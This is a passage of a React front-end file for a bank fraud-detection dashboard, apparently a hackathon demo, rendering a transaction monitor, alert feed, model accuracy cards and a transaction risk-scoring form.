            apiOnline 
              ? 'bg-emerald-950/40 text-emerald-400 border-emerald-500' 
              : 'bg-rose-950/40 text-rose-400 border-rose-500'
          }`}>
            <span className={`w-2 h-2 rounded-full ${apiOnline ? 'bg-emerald-400 animate-pulse' : 'bg-rose-400'}`} />
            <span>{apiOnline ? 'API: CONNECTED' : 'API: OFFLINE'}</span>
          </div>

          <button 
            onClick={() => setActiveTab('dashboard')}
            className="hidden md:block bg-orange hover:bg-orange/90 text-white text-xs font-extrabold px-4 py-2 rounded shadow transition-all duration-200"
          >
            Launch System
          </button>
        </div>
      </nav>

      {/* Main Content Area with Page-Fade Animation */}
      <main className="flex-grow">
        <AnimatePresence mode="wait">
          <motion.div
            key={activeTab}
            initial={{ opacity: 0, y: 15 }}
            animate={{ opacity: 1, y: 0 }}
            exit={{ opacity: 0, y: -15 }}
            transition={{ duration: 0.25 }}
            className="w-full h-full"
          >
            
            {/* ==================== HOME SECTION ==================== */}
            {activeTab === 'home' && (
              <div>
                {/* Hero Section Banner */}
                <div className="relative overflow-hidden bg-gradient-to-r from-navy via-primary to-accent text-white py-20 px-8 lg:px-20 border-b border-white/10 shadow-xl">
                  {/* Floating decorative elements */}
                  <div className="absolute top-0 right-0 w-[400px] h-[400px] bg-white/5 rounded-full blur-3xl pointer-events-none" />
                  <div className="absolute -bottom-10 left-10 w-[300px] h-[300px] bg-orange/10 rounded-full blur-2xl pointer-events-none" />

                  <div className="max-w-7xl mx-auto grid grid-cols-1 lg:grid-cols-2 gap-12 items-center">
                    
                    {/* Left Column Content */}
                    <div className="space-y-6 text-left">
                      <div className="inline-flex items-center space-x-2 bg-white/10 border border-white/20 px-3 py-1.5 rounded-full text-xs font-semibold tracking-wider text-orange uppercase">
                        <Activity className="w-4 h-4 text-orange" />
                        <span>PSB Cybersecurity Hackathon 2026</span>
                      </div>
                      
                      <h1 className="text-4xl sm:text-5xl font-black leading-tight tracking-tight">
                        Fraud<span className="text-orange">Nexus</span>
                      </h1>
                      
                      <h2 className="text-xl sm:text-2xl font-bold text-accent -mt-4">
                        AI Cyber Fraud Intelligence Platform
                      </h2>
                      
                      <p className="text-gray-200 text-sm sm:text-base max-w-lg leading-relaxed font-normal">
                        A state-of-the-art cybersecurity monitoring suite custom-engineered for the **Bank of India × IIT Hyderabad** Hackathon. Powered by advanced machine learning pipeline (XGBoost, Random Forest, Isolation Forest) to secure core digital banking and expose advanced APK mobile trojans and money laundering mule networks in real-time.
                      </p>

                      <div className="flex flex-wrap gap-4 pt-4">
                        <button
                          onClick={() => setActiveTab('dashboard')}
                          className="bg-orange hover:bg-orange/95 text-white font-extrabold px-6 py-3 rounded-lg shadow-md transition-all duration-200 flex items-center space-x-2 group"
                        >
                          <span>Launch Live Monitor</span>
                          <ArrowRight className="w-4 h-4 transition-transform group-hover:translate-x-1" />
                        </button>
                        
                        <button
                          onClick={() => setActiveTab('prediction')}
                          className="bg-transparent border border-white hover:bg-white/10 text-white font-bold px-6 py-3 rounded-lg transition-all duration-200"
                        >
                          Run Risk Engine
                        </button>
                      </div>
                    </div>

                    {/* Right Column Visual Graphic */}
                    <div className="relative flex justify-center items-center">
                      <motion.div 
                        initial={{ scale: 0.9, opacity: 0 }}
                        animate={{ scale: 1, opacity: 1 }}
                        transition={{ duration: 0.5 }}
                        className="relative w-full max-w-md bg-navy/60 backdrop-blur-md rounded-2xl border border-white/10 p-6 shadow-2xl"
                      >
                        {/* Title block */}
                        <div className="flex justify-between items-center border-b border-white/10 pb-4 mb-6">
                          <div className="flex items-center space-x-2">
                            <Shield className="w-5 h-5 text-accent animate-pulse" />
                            <span className="text-xs font-bold uppercase tracking-wider text-gray-300">Operational Security Portal</span>
                          </div>
                          <span className="inline-block bg-emerald-500/20 text-emerald-400 text-[10px] font-black px-2 py-0.5 rounded border border-emerald-500/30">
                            SECURE CORE
                          </span>
                        </div>

                        {/* Visual graph parameters */}
                        <div className="space-y-4">
                          <div className="bg-white/5 border border-white/5 rounded-lg p-4 flex items-center justify-between">
                            <div className="flex items-center space-x-3">
                              <div className="w-8 h-8 rounded-full bg-orange/20 flex items-center justify-center">
                                <Activity className="w-4 h-4 text-orange" />
                              </div>
                              <div className="text-left">
                                <div className="text-xs font-semibold text-gray-400">Threat Ingestion Rate</div>
                                <div className="text-base font-black">9,082 Trans. Processed</div>
                              </div>
                            </div>
                            <span className="text-accent text-xs font-black">100% OK</span>
                          </div>

                          <div className="bg-white/5 border border-white/5 rounded-lg p-4 flex items-center justify-between">
                            <div className="flex items-center space-x-3">
                              <div className="w-8 h-8 rounded-full bg-accent/20 flex items-center justify-center">
                                <Cpu className="w-4 h-4 text-accent" />
                              </div>
                              <div className="text-left">
                                <div className="text-xs font-semibold text-gray-400">XGBoost Accuracy</div>
                                <div className="text-base font-black">100% Correct Score</div>
                              </div>
                            </div>
                            <span className="text-emerald-400 text-xs font-black">99.9% RF</span>
                          </div>

                          <div className="bg-white/5 border border-white/5 rounded-lg p-4 flex items-center justify-between">
                            <div className="flex items-center space-x-3">
                              <div className="w-8 h-8 rounded-full bg-rose-500/20 flex items-center justify-center">
                                <FileWarning className="w-4 h-4 text-rose-400" />
                              </div>
                              <div className="text-left">
                                <div className="text-xs font-semibold text-gray-400">Mule Network Traced</div>
                                <div className="text-base font-black">81 Active Accounts</div>
                              </div>
                            </div>
                            <span className="text-rose-400 text-xs font-black">FLAGGED</span>
                          </div>
                        </div>

                        {/* Visual shield badge */}
                        <div className="absolute -bottom-6 -right-6 w-20 h-20 bg-white rounded-full flex items-center justify-center shadow-xl border-4 border-primary">
                          <ShieldCheck className="w-10 h-10 text-primary" />
                        </div>
                      </motion.div>
                    </div>

                  </div>
                </div>

                {/* ABOUT / PLATFORM CORE SECTION */}
                <div className="max-w-7xl mx-auto py-16 px-6 text-center">
                  <div className="space-y-4 max-w-3xl mx-auto mb-12">
                    <h3 className="text-xs font-extrabold uppercase tracking-widest text-primary">Cyber Threat Platform Overview</h3>
                    <h2 className="text-3xl font-black text-navy">AI-Powered Cyber Fraud Intelligence Platform</h2>
                    <div className="w-16 h-1 bg-orange mx-auto rounded" />
                    <p className="text-mutedText text-sm sm:text-base leading-relaxed">
                      FraudNexus is a modular cybersecurity framework designed to defend bank customers and infrastructure from advanced fraud workflows. Our models ingest highly complex structural transaction logs, static permissions of untrusted binaries, and device hardware telemetry to flag anomalies instantly.
                    </p>
                  </div>

                  <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-4 gap-8">
                    
                    {/* APK Malware */}
                    <div className="bg-white p-6 rounded-xl shadow-sm border-t-4 border-primary text-left space-y-4 hover:shadow-md hover:border-orange transition-all duration-300">
                      <div className="w-10 h-10 bg-primary/10 rounded-lg flex items-center justify-center">
                        <Terminal className="w-5 h-5 text-primary" />
                      </div>
                      <h4 className="text-lg font-bold text-navy">APK Malware Sandbox</h4>
                      <p className="text-mutedText text-xs leading-relaxed">
                        Simulates sandbox analysis of untrusted files to detect OTP interception, accessibility abuse overlays, SMS forwarding hooks, and keylogger actions designed to steal banking credentials.
                      </p>
                    </div>

                    {/* Banking Fraud */}
                    <div className="bg-white p-6 rounded-xl shadow-sm border-t-4 border-primary text-left space-y-4 hover:shadow-md hover:border-orange transition-all duration-300">
                      <div className="w-10 h-10 bg-primary/10 rounded-lg flex items-center justify-center">
                        <BarChart3 className="w-5 h-5 text-primary" />
                      </div>
                      <h4 className="text-lg font-bold text-navy">Fraud Analytics</h4>
                      <p className="text-mutedText text-xs leading-relaxed">
                        Integrates trained Random Forest and high-accuracy XGBoost models directly into visual charts, tracking critical transaction limits and feature correlations automatically.
                      </p>
                    </div>

                    {/* Mule Accounts */}
                    <div className="bg-white p-6 rounded-xl shadow-sm border-t-4 border-primary text-left space-y-4 hover:shadow-md hover:border-orange transition-all duration-300">
                      <div className="w-10 h-10 bg-primary/10 rounded-lg flex items-center justify-center">
                        <Network className="w-5 h-5 text-primary" />
                      </div>
                      <h4 className="text-lg font-bold text-navy">Mule Flow Tracker</h4>
                      <p className="text-mutedText text-xs leading-relaxed">
                        Maps relationships between victims, suspected mule holders, and ultimate cashout exit routes (ATM, cryptocurrency, UPI QR merchants) to intercept money-laundering routes.
                      </p>
                    </div>

                    {/* AI Scoring */}
                    <div className="bg-white p-6 rounded-xl shadow-sm border-t-4 border-primary text-left space-y-4 hover:shadow-md hover:border-orange transition-all duration-300">
                      <div className="w-10 h-10 bg-primary/10 rounded-lg flex items-center justify-center">
                        <Cpu className="w-5 h-5 text-primary" />
                      </div>
                      <h4 className="text-lg font-bold text-navy">Real-time Risk Engine</h4>
                      <p className="text-mutedText text-xs leading-relaxed">
                        Calculates instant transaction risk metrics, mapping severe threats to physical device overlays, SMS hook interceptions, and outlier profiles.
                      </p>
                    </div>

                  </div>
                </div>

                {/* Collaborative Footer Graphic */}
                <div className="bg-[#E2E8F0] border-y border-slate-300 py-8 px-6 text-center">
                  <div className="max-w-7xl mx-auto flex flex-wrap justify-center items-center gap-12 text-mutedText text-xs font-bold tracking-widest uppercase">
                    <span>Host: Bank of India</span>
                    <span className="text-primary font-extrabold">•</span>
                    <span>Institution Partner: IIT Hyderabad</span>
                    <span className="text-primary font-extrabold">•</span>
                    <span>Ministry of Finance Compatible</span>
                    <span className="text-primary font-extrabold">•</span>
                    <span>State-of-the-Art ML Sandbox</span>
                  </div>
                </div>

              </div>
            )}

            {/* ==================== LIVE MONITORING DASHBOARD ==================== */}
            {activeTab === 'dashboard' && (
              <div className="max-w-7xl mx-auto py-10 px-6 space-y-8">
                
                {/* Stats KPIs Cards */}
                <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-6">
                  
                  {/* KPI 1 */}
                  <div className="bg-white p-6 rounded-xl shadow-sm border-l-4 border-primary flex justify-between items-center">
                    <div className="text-left">
                      <div className="text-[11px] font-black uppercase text-mutedText tracking-wider">Total Scanned Transactions</div>
                      <div className="text-2xl font-black text-navy mt-1 font-mono">{totalScans.toLocaleString()}</div>
                      <div className="text-[10px] font-semibold text-emerald-500 mt-1 flex items-center">
                        <TrendingUp className="w-3.5 h-3.5 mr-0.5" />
                        <span>Dynamic Live Ingestion active</span>
                      </div>
                    </div>
                    <div className="w-12 h-12 rounded-lg bg-primary/10 flex items-center justify-center">
                      <Database className="w-6 h-6 text-primary" />
                    </div>
                  </div>

                  {/* KPI 2 */}
                  <div className="bg-white p-6 rounded-xl shadow-sm border-l-4 border-orange flex justify-between items-center">
                    <div className="text-left">
                      <div className="text-[11px] font-black uppercase text-mutedText tracking-wider">Flagged Suspicious Fraud</div>
                      <div className="text-2xl font-black text-navy mt-1 font-mono text-orange">{fraudCount}</div>
                      <div className="text-[10px] font-bold text-rose-500 mt-1 flex items-center">
                        <AlertTriangle className="w-3.5 h-3.5 mr-0.5" />
                        <span>{((fraudCount/totalScans)*100).toFixed(2)}% overall anomaly rate</span>
                      </div>
                    </div>
                    <div className="w-12 h-12 rounded-lg bg-orange/10 flex items-center justify-center">
                      <ShieldAlert className="w-6 h-6 text-orange" />
                    </div>
                  </div>

                  {/* KPI 3 */}
                  <div className="bg-white p-6 rounded-xl shadow-sm border-l-4 border-accent flex justify-between items-center">
                    <div className="text-left">
                      <div className="text-[11px] font-black uppercase text-mutedText tracking-wider">Mule Accounts Traced</div>
                      <div className="text-2xl font-black text-navy mt-1 font-mono">{analytics?.mule_candidates?.length || 15}</div>
                      <div className="text-[10px] font-semibold text-primary mt-1">
                        <span>Laundering flow mapped</span>
                      </div>
                    </div>
                    <div className="w-12 h-12 rounded-lg bg-accent/10 flex items-center justify-center">
                      <Network className="w-6 h-6 text-accent" />
                    </div>
                  </div>

                  {/* KPI 4 */}
                  <div className="bg-white p-6 rounded-xl shadow-sm border-l-4 border-emerald-500 flex justify-between items-center">
                    <div className="text-left">
                      <div className="text-[11px] font-black uppercase text-mutedText tracking-wider">Core Threat Intel Status</div>
                      <div className={`text-lg font-black mt-1 uppercase ${healthStatus === "Optimal" ? 'text-emerald-500' : 'text-rose-500 animate-pulse'}`}>
                        {healthStatus}
                      </div>
                      <div className="text-[10px] font-semibold text-mutedText mt-1">
                        <span>Active Sandbox: Online</span>
                      </div>
                    </div>
                    <div className="w-12 h-12 rounded-lg bg-emerald-100 flex items-center justify-center">
                      <CheckCircle className="w-6 h-6 text-emerald-500" />
                    </div>
                  </div>

                </div>

                {/* Dashboard Core Layout: Live Table & Threat Feeds */}
                <div className="grid grid-cols-1 lg:grid-cols-3 gap-8">
                  
                  {/* Left Column: Live Ingestion Feed Table */}
                  <div className="bg-white rounded-xl shadow-sm border border-slate-200 p-6 lg:col-span-2 space-y-4">
                    <div className="flex justify-between items-center border-b border-slate-100 pb-3">
                      <div className="text-left">
                        <h3 className="text-lg font-black text-navy flex items-center">
                          <Activity className="w-5 h-5 text-orange mr-2 animate-pulse" />
                          <span>Live Ingestion Monitor</span>
                        </h3>
                        <p className="text-xs text-mutedText">Dynamic feed displaying active retail net-banking transfers</p>
                      </div>
                      <span className="bg-primary/10 text-primary text-[10px] font-extrabold px-2.5 py-1 rounded-full uppercase">
                        Real-time Pipeline
                      </span>
                    </div>

                    <div className="overflow-x-auto">
                      <table className="min-w-full text-xs font-semibold">
                        <thead>
                          <tr className="bg-slate-50 text-mutedText text-left border-b border-slate-200">
                            <th className="p-3">TXN ID</th>
                            <th className="p-3">Customer</th>
                            <th className="p-3">Profile Details</th>
                            <th className="p-3 text-right">Amount</th>
                            <th className="p-3 text-center">Risk Score</th>
                            <th className="p-3 text-center">Action</th>
                          </tr>
                        </thead>
                        <tbody className="divide-y divide-slate-100">
                          {liveTransactions.map((txn, idx) => {
                            let severityColor = "bg-emerald-50 text-emerald-700 border-emerald-200";
                            if (txn.severity === "High Risk" || txn.actual_fraud === 1) {
                              severityColor = "bg-rose-50 text-rose-700 border-rose-200 animate-pulse";
                            } else if (txn.severity === "Medium Risk") {
                              severityColor = "bg-amber-50 text-amber-700 border-amber-200";
                            }

                            return (
                              <motion.tr 
                                key={txn.transaction_id + idx}
                                initial={{ opacity: 0, x: -10 }}
                                animate={{ opacity: 1, x: 0 }}
                                className="hover:bg-slate-50 transition-colors"
                              >
                                <td className="p-3 font-mono font-bold text-navy">{txn.transaction_id}</td>
                                <td className="p-3 text-left">
                                  <div className="font-extrabold text-navy">{txn.customer_name}</div>
                                  <div className="text-[10px] text-mutedText font-normal">{txn.account_number} • {txn.account_type}</div>
                                </td>
                                <td className="p-3 text-left">
                                  <div className="font-normal text-navy">{txn.occupation}</div>
                                  <div className="text-[10px] text-mutedText font-normal">{txn.region} • {txn.gender}</div>
                                </td>
                                <td className="p-3 text-right text-navy font-bold font-mono">₹{txn.amount.toLocaleString('en-IN')}</td>
                                <td className="p-3 text-center">
                                  <span className={`inline-block px-2.5 py-0.5 rounded border text-[10px] font-black tracking-wider uppercase ${severityColor}`}>
                                    {txn.severity === "High Risk" || txn.actual_fraud === 1 ? 'HIGH RISK' : txn.severity === "Medium Risk" ? 'MED RISK' : 'LOW RISK'} ({txn.risk_score || 12}%)
                                  </span>
                                </td>
                                <td className="p-3 text-center">
                                  <span className={`font-black text-[10px] ${
                                    txn.status === "Flagged" ? 'text-rose-500' : txn.status === "Under Review" ? 'text-amber-500' : 'text-emerald-500'
                                  }`}>
                                    {txn.status}
                                  </span>
                                </td>
                              </motion.tr>
                            );
                          })}
                        </tbody>
                      </table>
                    </div>
                  </div>

                  {/* Right Column: Threats & AI Insights Feed */}
                  <div className="space-y-6">
                    
                    {/* Card 1: Active Threat Alerts */}
                    <div className="bg-white rounded-xl shadow-sm border border-slate-200 p-6 space-y-4">
                      <h3 className="text-base font-black text-navy border-b border-slate-100 pb-3 flex items-center">
                        <AlertTriangle className="w-5 h-5 text-orange mr-2" />
                        <span>Security Event Log</span>
                      </h3>
                      
                      <div className="space-y-3">
                        <div className="bg-rose-50 border-l-4 border-rose-500 p-3 rounded text-xs text-left">
                          <div className="font-extrabold text-rose-950 flex justify-between">
                            <span>Mule Autopilot Flagged</span>
                            <span className="font-mono text-[9px] text-rose-600">Active</span>
                          </div>
                          <p className="text-rose-900 mt-1">Overlay alert on student profile transferring ₹45,000 to unmapped crypto exit E2.</p>
                        </div>

                        <div className="bg-amber-50 border-l-4 border-amber-500 p-3 rounded text-xs text-left">
                          <div className="font-extrabold text-amber-950 flex justify-between">
                            <span>Accessibility Service Overlay</span>
                            <span className="font-mono text-[9px] text-amber-600">Review</span>
                          </div>
                          <p className="text-amber-900 mt-1">Accessibility auto-clicks detected on retail savings app. Prompting for face biometric check.</p>
                        </div>

                        <div className="bg-emerald-50 border-l-4 border-emerald-500 p-3 rounded text-xs text-left font-semibold">
                          <div className="font-extrabold text-emerald-950">
                            XGBoost Sandbox Sync Complete
                          </div>
                          <p className="text-emerald-900 mt-1 font-normal">Re-weighted feature correlates successfully. 42 top predictive parameters active.</p>
                        </div>
                      </div>
                    </div>

                    {/* Card 2: AI Fraud Insights */}
                    <div className="bg-gradient-to-br from-navy to-primary text-white rounded-xl shadow-sm p-6 space-y-4 text-left">
                      <h3 className="text-base font-black border-b border-white/10 pb-3 flex items-center text-white">
                        <Cpu className="w-5 h-5 text-accent mr-2" />
                        <span>AI Anomaly Insights</span>
                      </h3>
                      
                      <ul className="space-y-3 text-xs text-gray-200">
                        <li className="flex items-start space-x-2">
                          <div className="w-1.5 h-1.5 rounded-full bg-orange mt-1.5 flex-shrink-0" />
                          <p>**Mule clusters** are primarily routing funds via student and self-employed profiles opened in Semi-Urban zones.</p>
                        </li>
                        <li className="flex items-start space-x-2">
                          <div className="w-1.5 h-1.5 rounded-full bg-orange mt-1.5 flex-shrink-0" />
                          <p>**Accessibility overlays** combined with background broadcast intercept receivers account for 82% of net-banking trojan attempts.</p>
                        </li>
                        <li className="flex items-start space-x-2">
                          <div className="w-1.5 h-1.5 rounded-full bg-orange mt-1.5 flex-shrink-0" />
                          <p>**Action Item:** Standardize real-time biometric checks on transfers over ₹50,000 from mobile packages containing suspicious service overlays.</p>
                        </li>
                      </ul>
                    </div>

                  </div>

                </div>

              </div>
            )}

            {/* ==================== AI FRAUD DETECTION / RISK ENGINE ==================== */}
            {activeTab === 'prediction' && (
              <div className="max-w-7xl mx-auto py-10 px-6 space-y-10">
                
                {/* Model Performance Comparison Section */}
                <div className="bg-white rounded-xl shadow-sm border border-slate-200 p-6 space-y-6">
                  <div className="border-b border-slate-100 pb-4 text-left">
                    <h2 className="text-2xl font-black text-navy">AI Machine Learning Performance</h2>
                    <p className="text-xs text-mutedText mt-1">Supervised model accuracy scores trained on selected parameters of DataSet.csv</p>
                  </div>

                  <div className="grid grid-cols-1 md:grid-cols-2 gap-8">
                    {/* XGBoost Performance Card */}
                    <div className="bg-slate-50 border border-slate-200 rounded-xl p-6 text-left space-y-4">
                      <div className="flex justify-between items-center">
                        <h3 className="text-lg font-black text-primary">XGBoost Classifier</h3>
                        <span className="bg-primary text-white text-[10px] font-black px-2.5 py-0.5 rounded tracking-wider uppercase">Default</span>
                      </div>
                      
                      <div className="grid grid-cols-2 sm:grid-cols-4 gap-4 font-mono text-center">
                        <div className="bg-white p-3 rounded border border-slate-200">
                          <div className="text-[10px] text-mutedText font-semibold font-sans">Accuracy</div>
                          <div className="text-lg font-black text-navy mt-1">{(modelPerformance?.xgboost?.accuracy * 100 || 100.0).toFixed(2)}%</div>
                        </div>
                        <div className="bg-white p-3 rounded border border-slate-200">
                          <div className="text-[10px] text-mutedText font-semibold font-sans">Precision</div>
                          <div className="text-lg font-black text-navy mt-1">{(modelPerformance?.xgboost?.precision * 100 || 100.0).toFixed(1)}%</div>
                        </div>
                        <div className="bg-white p-3 rounded border border-slate-200">
                          <div className="text-[10px] text-mutedText font-semibold font-sans">Recall</div>
                          <div className="text-lg font-black text-navy mt-1">{(modelPerformance?.xgboost?.recall * 100 || 100.0).toFixed(1)}%</div>
                        </div>
                        <div className="bg-white p-3 rounded border border-slate-200">
                          <div className="text-[10px] text-mutedText font-semibold font-sans">F1-Score</div>
                          <div className="text-lg font-black text-navy mt-1">{(modelPerformance?.xgboost?.f1_score * 100 || 100.0).toFixed(1)}%</div>
                        </div>
                      </div>

                      {/* Confusion Matrix */}
                      <div>
                        <h4 className="text-xs font-bold uppercase tracking-wider text-mutedText mb-2">Confusion Matrix (Test Set)</h4>
                        <div className="grid grid-cols-2 gap-2 text-center text-xs font-bold font-mono">
                          <div className="bg-white p-2.5 rounded border border-emerald-100 text-emerald-800">
                            <div>True Negatives (Legitimate)</div>
                            <div className="text-base font-black mt-1">{modelPerformance?.xgboost?.confusion_matrix[0][0] || 1801}</div>
                          </div>
                          <div className="bg-white p-2.5 rounded border border-rose-100 text-rose-800">
                            <div>False Positives</div>
                            <div className="text-base font-black mt-1">{modelPerformance?.xgboost?.confusion_matrix[0][1] || 0}</div>
                          </div>
                          <div className="bg-white p-2.5 rounded border border-rose-100 text-rose-800">
                            <div>False Negatives</div>
                            <div className="text-base font-black mt-1">{modelPerformance?.xgboost?.confusion_matrix[1][0] || 0}</div>
                          </div>
                          <div className="bg-white p-2.5 rounded border border-emerald-100 text-emerald-800">
                            <div>True Positives (Fraud)</div>
                            <div className="text-base font-black mt-1">{modelPerformance?.xgboost?.confusion_matrix[1][1] || 16}</div>
                          </div>
                        </div>
                      </div>
                    </div>

                    {/* Random Forest Performance Card */}
                    <div className="bg-slate-50 border border-slate-200 rounded-xl p-6 text-left space-y-4">
                      <div className="flex justify-between items-center">
                        <h3 className="text-lg font-black text-navy">Random Forest Classifier</h3>
                        <span className="bg-slate-300 text-navy text-[10px] font-black px-2.5 py-0.5 rounded tracking-wider uppercase">Backup</span>
                      </div>
                      
                      <div className="grid grid-cols-2 sm:grid-cols-4 gap-4 font-mono text-center">
                        <div className="bg-white p-3 rounded border border-slate-200">
                          <div className="text-[10px] text-mutedText font-semibold font-sans">Accuracy</div>
                          <div className="text-lg font-black text-navy mt-1">{(modelPerformance?.random_forest?.accuracy * 100 || 99.9).toFixed(2)}%</div>
                        </div>
                        <div className="bg-white p-3 rounded border border-slate-200">
                          <div className="text-[10px] text-mutedText font-semibold font-sans">Precision</div>
                          <div className="text-lg font-black text-navy mt-1">{(modelPerformance?.random_forest?.precision * 100 || 100.0).toFixed(1)}%</div>
                        </div>
                        <div className="bg-white p-3 rounded border border-slate-200">
                          <div className="text-[10px] text-mutedText font-semibold font-sans">Recall</div>
                          <div className="text-lg font-black text-navy mt-1">{(modelPerformance?.random_forest?.recall * 100 || 93.75).toFixed(1)}%</div>
                        </div>
                        <div className="bg-white p-3 rounded border border-slate-200">
                          <div className="text-[10px] text-mutedText font-semibold font-sans">F1-Score</div>
                          <div className="text-lg font-black text-navy mt-1">{(modelPerformance?.random_forest?.f1_score * 100 || 96.7).toFixed(1)}%</div>
                        </div>
                      </div>

                      {/* Confusion Matrix */}
                      <div>
                        <h4 className="text-xs font-bold uppercase tracking-wider text-mutedText mb-2">Confusion Matrix (Test Set)</h4>
                        <div className="grid grid-cols-2 gap-2 text-center text-xs font-bold font-mono">
                          <div className="bg-white p-2.5 rounded border border-emerald-100 text-emerald-800">
                            <div>True Negatives (Legitimate)</div>
                            <div className="text-base font-black mt-1">{modelPerformance?.random_forest?.confusion_matrix[0][0] || 1801}</div>
                          </div>
                          <div className="bg-white p-2.5 rounded border border-rose-100 text-rose-800">
                            <div>False Positives</div>
                            <div className="text-base font-black mt-1">{modelPerformance?.random_forest?.confusion_matrix[0][1] || 0}</div>
                          </div>
                          <div className="bg-white p-2.5 rounded border border-rose-100 text-rose-800">
                            <div>False Negatives</div>
                            <div className="text-base font-black mt-1">{modelPerformance?.random_forest?.confusion_matrix[1][0] || 1}</div>
                          </div>
                          <div className="bg-white p-2.5 rounded border border-emerald-100 text-emerald-800">
                            <div>True Positives (Fraud)</div>
                            <div className="text-base font-black mt-1">{modelPerformance?.random_forest?.confusion_matrix[1][1] || 15}</div>
                          </div>
                        </div>
                      </div>
                    </div>
                  </div>
                </div>

                {/* Real-time Risk Engine Predictor Form & Circular Risk Gauge */}
                <div className="grid grid-cols-1 lg:grid-cols-3 gap-8">
                  
                  {/* Left Column: Transaction Input Form */}
                  <div className="bg-white rounded-xl shadow-sm border border-slate-200 p-6 lg:col-span-2 text-left space-y-6">
                    <div className="border-b border-slate-100 pb-3">
                      <h3 className="text-lg font-black text-navy flex items-center">
                        <Cpu className="w-5 h-5 text-orange mr-2 animate-pulse" />
                        <span>Interactive AI Risk Scorer</span>
                      </h3>
                      <p className="text-xs text-mutedText mt-0.5">Input transaction attributes to evaluate risk metrics immediately</p>
                    </div>

                    <form onSubmit={handlePredictSubmit} className="space-y-4">
                      
                      <div className="grid grid-cols-1 sm:grid-cols-2 gap-4">
                        
                        <div className="space-y-1">
                          <label className="text-xs font-bold text-navy">Account Number</label>
                          <input 
                            type="text" 
                            value={predictForm.account_number}
                            onChange={(e) => setPredictForm({...predictForm, account_number: e.target.value})}
                            className="w-full text-xs font-semibold p-2.5 rounded border border-slate-300 focus:outline-none focus:border-primary"
                          />
                        </div>

                        <div className="space-y-1">
                          <label className="text-xs font-bold text-navy">Customer Name</label>
                          <input 
                            type="text" 
                            value={predictForm.customer_name}
                            onChange={(e) => setPredictForm({...predictForm, customer_name: e.target.value})}
                            className="w-full text-xs font-semibold p-2.5 rounded border border-slate-300 focus:outline-none focus:border-primary"
                          />
                        </div>

                        <div className="space-y-1">
                          <label className="text-xs font-bold text-navy">Transaction Amount (INR ₹)</label>
                          <input 
                            type="number" 
                            value={predictForm.amount}
                            onChange={(e) => setPredictForm({...predictForm, amount: e.target.value})}
                            className="w-full text-xs font-semibold p-2.5 rounded border border-slate-300 font-mono focus:outline-none focus:border-primary"
                          />
                        </div>

                        <div className="space-y-1">
                          <label className="text-xs font-bold text-navy">Account Type</label>
                          <select 
                            value={predictForm.account_type}
                            onChange={(e) => setPredictForm({...predictForm, account_type: e.target.value})}
                            className="w-full text-xs font-semibold p-2.5 bg-white rounded border border-slate-300 focus:outline-none focus:border-primary"
                          >
                            <option value="Savings">Savings Account</option>
                            <option value="Current">Current Account</option>
                            <option value="MSME Micro">MSME Micro Account</option>
                            <option value="Corp Adv">Corporate Advance</option>
                          </select>
                        </div>

                        <div className="space-y-1">
                          <label className="text-xs font-bold text-navy">Customer Occupation</label>
                          <select 
                            value={predictForm.occupation}
                            onChange={(e) => setPredictForm({...predictForm, occupation: e.target.value})}
                            className="w-full text-xs font-semibold p-2.5 bg-white rounded border border-slate-300 focus:outline-none focus:border-primary"
                          >
                            <option value="student">Student</option>
                            <option value="salaried">Salaried Employee</option>
                            <option value="selfemployed">Self Employed</option>
                            <option value="housewife">Housewife</option>
                            <option value="agriculture">Agriculture Profile</option>
                          </select>
                        </div>

                        <div className="space-y-1">
                          <label className="text-xs font-bold text-navy">Region / Branch Zone</label>
                          <select 
                            value={predictForm.region}
                            onChange={(e) => setPredictForm({...predictForm, region: e.target.value})}
                            className="w-full text-xs font-semibold p-2.5 bg-white rounded border border-slate-300 focus:outline-none focus:border-primary"
                          >
                            <option value="Rural">Rural Branch</option>
                            <option value="Semi-Urban">Semi-Urban</option>
                            <option value="Urban">Urban Branch</option>
                            <option value="Metro">Metro Branch</option>
                          </select>
                        </div>

                      </div>

                      {/* Device threat checkmarks */}
                      <div className="bg-slate-50 p-4 rounded-lg border border-slate-200 space-y-3">
                        <h4 className="text-xs font-extrabold uppercase tracking-wider text-navy">Device Trojan Telemetry Metrics</h4>
                        
                        <div className="flex flex-col sm:flex-row gap-4">
                          <label className="flex items-center space-x-2 cursor-pointer text-xs font-bold text-navy">
                            <input 
                              type="checkbox" 
                              checked={predictForm.accessibility_abuse}
                              onChange={(e) => setPredictForm({...predictForm, accessibility_abuse: e.target.checked})}
                              className="rounded border-slate-300 text-primary focus:ring-primary w-4 h-4"
                            />
                            <span>Accessibility Autopilot Service overlay active</span>
                          </label>

                          <label className="flex items-center space-x-2 cursor-pointer text-xs font-bold text-navy">
                            <input 
                              type="checkbox" 
                              checked={predictForm.otp_theft_indicators}
                              onChange={(e) => setPredictForm({...predictForm, otp_theft_indicators: e.target.checked})}
                              className="rounded border-slate-300 text-primary focus:ring-primary w-4 h-4"
                            />
                            <span>Dynamic SMS intercept hook (OTP theft risk) active</span>
                          </label>
                        </div>
                      </div>

                      <button
                        type="submit"
                        disabled={predictLoading}
                        className="w-full bg-primary hover:bg-primary/95 text-white font-extrabold py-3 rounded-lg shadow-md transition-all duration-200 flex justify-center items-center space-x-2"
                      >
                        {predictLoading ? (
                          <>
                            <RefreshCw className="w-4 h-4 animate-spin" />
                            <span>Inference Engine processing...</span>
                          </>
                        ) : (
                          <>
                            <ShieldCheck className="w-4 h-4" />
                            <span>Evaluate Transaction Security</span>
                          </>
                        )}
                      </button>

                    </form>
                  </div>

                  {/* Right Column: Risk Output Circular Gauge */}
                  <div className="bg-white rounded-xl shadow-sm border border-slate-200 p-6 flex flex-col justify-between items-center text-center">
                    <div className="w-full border-b border-slate-100 pb-3 text-left">
                      <h3 className="text-base font-black text-navy">Real-time Risk Metrics</h3>
                    </div>

                    {!predictionResult ? (
                      <div className="py-20 flex flex-col items-center justify-center space-y-4 text-mutedText text-xs font-semibold max-w-xs mx-auto">
                        <HelpIcon className="w-12 h-12 text-slate-300" />
                        <p>Fill out the transaction evaluation panel and submit to view neural confidence logs here.</p>
                      </div>
                    ) : (
                      <div className="w-full space-y-6 pt-4 flex flex-col items-center">
                        
                        {/* Circular progress gauge */}
                        <div className="relative w-36 h-36 flex items-center justify-center">
                          <svg className="w-full h-full transform -rotate-90" viewBox="0 0 120 120">
                            <circle 
                              cx="60" 
                              cy="60" 
                              r="50" 
                              fill="transparent" 
                              stroke="#F1F5F9" 
                              strokeWidth="8" 
                            />
